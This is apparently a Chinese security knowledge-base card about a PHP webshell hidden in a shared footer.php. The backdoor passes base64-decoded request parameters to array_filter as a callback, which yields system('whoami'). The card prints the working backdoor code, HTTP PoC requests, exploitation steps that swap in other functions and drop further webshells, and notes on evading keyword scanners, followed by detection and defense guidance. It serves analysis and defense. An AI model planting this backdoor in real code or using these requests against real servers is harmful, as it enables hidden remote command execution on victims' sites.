---
id: web-php-rce-webshell-array-filter-base64-callback-params
title: PHP 回调型后门 WebShell：array_filter 单元素数组 + base64_decode 请求参数分别提供命令与回调函数名（name=命令/pass=system）
type: scenario
domain: web
path: web/php/rce
technique: php-array-filter-base64-callback-webshell
tags:
- php
- rce
- webshell
- backdoor
- array-filter
- callback
- base64
- code-audit
- include-backdoor
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1329
  verified_at: '2026-12-16T18:50:27+08:00'
  notes: 已对照原文全文与9张图片核对：footer.php 的 if($_SERVER['SCRIPT_FILENAME']==__FILE__) 输出版权 else array_filter(array(base64_decode($data['name'])), base64_decode($data['pass']))、$data=array_merge($_POST,$_GET)、截图 URL ?name=d2hvYW1p&pass=c3lzdGVt 与页面底部输出 1www-data 均与原文一致；base64 对应 whoami→d2hvYW1p、system→c3lzdGVt 正确；array_filter 回调语义与 PHP8 assert 边界描述正确。原文未标注受影响版本，未设置；无 sources/URL/作者/文章ID，无赛事名。
url: /docs/web/php/rce/web-php-rce-webshell-array-filter-base64-callback-params/
draft: false
kb_aliases:
- array_filter 回调后门
- array_filter 单元素数组 webshell
- base64 参数回调 GetShell
- name 传命令 pass 传回调
- footer.php 后门
- 公共页脚后门
- array_merge($_POST,$_GET) 后门
- 双 base64 参数 webshell
---

## 一句话结论

在被公共 include 的 footer.php 等文件中，若出现 `array_filter(array(base64_decode($data["name"])), base64_decode($data["pass"]))`（`$data = array_merge($_POST,$_GET)`），则 `name` 参数经 base64 解码后作为回调的实参、`pass` 参数经 base64 解码后作为回调函数名，`array_filter` 会对单元素数组调用该回调：`name=d2hvYW1p&pass=c3lzdGVt` 即等价于 `array_filter(array("whoami"), "system")` → `system("whoami")`，任意引入该页脚的页面都能通过请求参数执行任意单参函数/命令，且请求中不出现 system、命令等明文字符串。

## 原理

- **公共数据合并**：`lib_common.php` 之类公共库执行 `$data = array_merge($_POST,$_GET);`，把 GET/POST 参数合成全局数组 `$data`（同名键由后面的 `$_GET` 覆盖 `$_POST`，故 URL query 参数有效）。
- **页脚后门**：footer.php 在正常页面渲染页脚的位置被 include，其逻辑为：

  ```php
  if ($_SERVER['SCRIPT_FILENAME'] == __FILE__) {
      echo '<p>© mycms</p>';
  } else {
      array_filter(array(base64_decode($data["name"])), base64_decode($data["pass"]));
  }
  ```

  只有被其它页面 include 时才执行 else 分支（直接访问 footer.php 只输出正常版权文案），属于藏在公共包含文件里的隐藏后门。
- **array_filter 的 callback 语义**：`array_filter(array $array, ?callable $callback = null, int $mode = 0)` 对数组每个元素调用 `$callback($value)`，返回 false 的元素被过滤。此处数组只有 1 个元素（`base64_decode($data["name"])`）、callback 是 `base64_decode($data["pass"])` 解出的函数名字符串，于是实际调用 `callable(name_decoded)`。`system("whoami")` 返回最后一行非空输出（真值），元素被保留，无其它副作用。
- **参数编码**：请求方把「命令」base64 编码后放入 `name`、把「回调函数名」base64 编码后放入 `pass`（如 `system` → `c3lzdGVt`，`whoami` → `d2hvYW1p`）。源码和流量关键字里都没有 `system`/`shell_exec`/`eval`，静态规则只按关键字很难命中；用 webshell 管理器的「回调函数 + 命令参数」模式即可连接。
- **等价写法与可换函数**：`array_filter(array($cmd), $func)` 这种「数组包参数 + 第二参 callable」是 PHP 回调型 webshell 的通用 sink 形态；第一参必须是数组，第二参只要是合法 callable 字符串即可。可 call `system`、`passthru`、`exec`、`shell_exec`、`popen`、`assert`（PHP 5/7 且 zend.assertions=1）等单参函数。
- **隐藏性**：后门仅使用 `array_filter`/`base64_decode` 等正常函数，无 `eval`/`assert` 字面量；函数名和命令都由 base64 编码，且仅当被其它页面 include 时（`$_SERVER['SCRIPT_FILENAME'] != __FILE__`）才触发，直接请求 footer.php 看不到后门效果。需审计公共 include 文件与全局 `$data` 合并点才能发现。
- **注意点**：`array_merge($_POST,$_GET)` 中同名键 GET 覆盖 POST（后者覆盖前者），用 GET 或 POST 均可，同时提交时 GET 有效。PHP 8 下 `assert` 字符串回调失效，但 `system` 等不受影响；若 `disable_functions` 禁用 `system` 等，需换其他未禁用的单参 callable。

## 触发条件

- 目标为 PHP Web 应用，存在被一个或多个正常页面 include 的公共文件（footer/header/公共模板）包含上述后门代码。
- 公共库或该文件把 `$_POST`/`$_GET` 合并进 `$data`（如 `$data = array_merge($_POST,$_GET)`），与后门处于同一作用域。
- 攻击者能访问会 include 该文件的任一页面，并可控制 `name`、`pass` 两个请求参数。
- 目标 PHP 允许 `array_filter` 接受字符串 callable（默认），至少存在一个未被 `disable_functions` 禁用的单参命令执行/代码执行函数（如 `system`）。
- 没有基于行为的 webshell 检测/文件完整性监控覆盖公共 include 文件。

## 利用步骤

1. 定位后门：在公共 include 文件（footer.php、header.php、config 等）中搜索 `array_filter(`、`base64_decode($data[`、`array_merge($_POST,$_GET)`；确认别的页面会 include 它（else 分支会执行）。
2. 计算 base64：`whoami` → `d2hvYW1p`，`system` → `c3lzdGVt`。
3. 访问任意引用该页脚的页面（如 `/`、`/index.php`、`/article.php?...`），附上 `?name=d2hvYW1p&pass=c3lzdGVt`。
4. 页面响应中查看命令回显（原文截图响应底部为命令输出 `www-data`）。
5. 换任意命令：`name = base64("id")` → `aWQ=`，`pass=c3lzdGVt`；需要其它函数时 `pass=base64("passthru")` 等。
6. 后续利用：`pass=base64("assert")`（PHP 5/7 且断言开启）配 `name=base64("system('whoami');")` 做多步操作；或用 `system` 执行写文件命令落 WebShell；按目标 `disable_functions` 选择可用 callable。

## PoC

```http
# 原文截图中的请求（GET 参数即可，$data = array_merge($_POST,$_GET)）
GET /?name=d2hvYW1p&pass=c3lzdGVt HTTP/1.1
Host: target

# 等价 PHP 解释：
# base64_decode('d2hvYW1p') = 'whoami'
# base64_decode('c3lzdGVt') = 'system'
# array_filter(array('whoami'), 'system')  →  system('whoami')
# 页面底部输出命令结果（如 www-data）
```

```http
# 其它命令/函数
GET /?name=aWQ=&pass=c3lzdGVt HTTP/1.1        # name=base64('id')，system('id')
GET /?name=d2hvYW1p&pass=cGFzc3RocnU= HTTP/1.1  # pass=base64('passthru')
```

```php
// 后门代码（被其它页面 include 时触发；直接访问 footer.php 只输出版权）
// $data = array_merge($_POST,$_GET);
if($_SERVER['SCRIPT_FILENAME']==__FILE__){
    echo '<p>© mycms</p>';
}else{
    array_filter(array(base64_decode($data["name"])), base64_decode($data["pass"]));
}
```

## 变体与关联

- **同类 callback sink 免杀 webshell**：[[web-php-rce-webshell-obscure-callback-uintersect]]（array_uintersect_uassoc 比较器 + 异或隐藏函数名）、[[web-php-rce-class-array-map-assert-webshell]]（类封装 + array_map(assert, $_POST)）、[[web-php-rce-filter-input-filter-callback-webshell]]（filter_input + FILTER_CALLBACK）。
- **array_filter 作条件回调**：[[web-php-rce-pbootcms-v301-backend-siteinfo-iflabel-backslash-arrayfilter-session-callback]] 中 `array_filter(['whoami'], session_id(...))` 从会话 id 取 `system` 回调并在模板注入的 eval 里调用；本卡是请求参数直接传 base64 回调名、并在公共 include 文件中独立调用，入口与隐藏方式均不同。
- **变体**：可改成 `array_map` 等其它 callable 函数；可更换参数名（cmd/func）；可去掉 base64 直接传 `?name=whoami&pass=system`（但更易被字符串特征发现）；回调可换 `passthru`、`shell_exec`、`exec`、`assert` 等。
- **识别/检索建议**：文本弱特征 `array_filter` 第二参数直接来自 `base64_decode($data[`、`$_GET`、`$_POST`；对 footer/footer.php 等公共模板做文件完整性监控。
- **边界**：若后门文件不被任何页面 include（else 分支永不触发）则无效；若 `array_merge($_POST,$_GET)` 与 footer 不共享作用域，或 `name/pass` 被别处覆盖，则不成立；若 `disable_functions` 禁用 system 等，需要找未禁用的 callable；PHP 8 的 assert 字符串回调不可用；该后门仍是 webshell，需结合 RASP/行为检测（请求可控值流入 callable）而非仅关键字。

## 检测与防御

- **检测**：
  - 文件/源码扫描：公共 include 文件中的 `array_filter(`、`array_map(`、`call_user_func(`、`register_shutdown_function(` 等第 2 参数为 `base64_decode($data[...])` / `$_GET[...]` / `$_POST[...]` 等请求可控值；排查 `array_merge($_POST,$_GET)` 后 `$data` 直接流入 callback 的调用；关注 footer.php/header.php 的 `SCRIPT_FILENAME==__FILE__` 隐藏分支。
  - 流量/WAF：对参数值做 base64 解码后检查（`c3lzdGVt`、`cGFzc3RocnU=` 等）；参数 `pass`/`name` 频繁出现 base64 串且页面随即返回命令输出。
  - RASP：hook 动态 callable 调用（`array_filter/array_map/call_user_func` 的回调来自请求）与命令执行函数调用栈。
- **防御**：
  - 立即清除/替换公共文件中的后门代码；对公共 include 文件做完整性校验与代码评审。
  - 严格避免把请求数据（解码后也算）作为 callable 等敏感上下文；必须映射时使用固定白名单。
  - `disable_functions` 禁用 `system/passthru/exec/shell_exec/popen/proc_open` 等；开启 `open_basedir`、最小权限运行 Web 进程；限制 assert 可用性（PHP 8 已移除 assert 字符串求值，`zend.assertions=-1`）。
  - WAF/RASP 行为检测：请求参数流入数组回调/命令执行函数；webshell 行为特征（单参数命令执行、响应输出命令回显）。
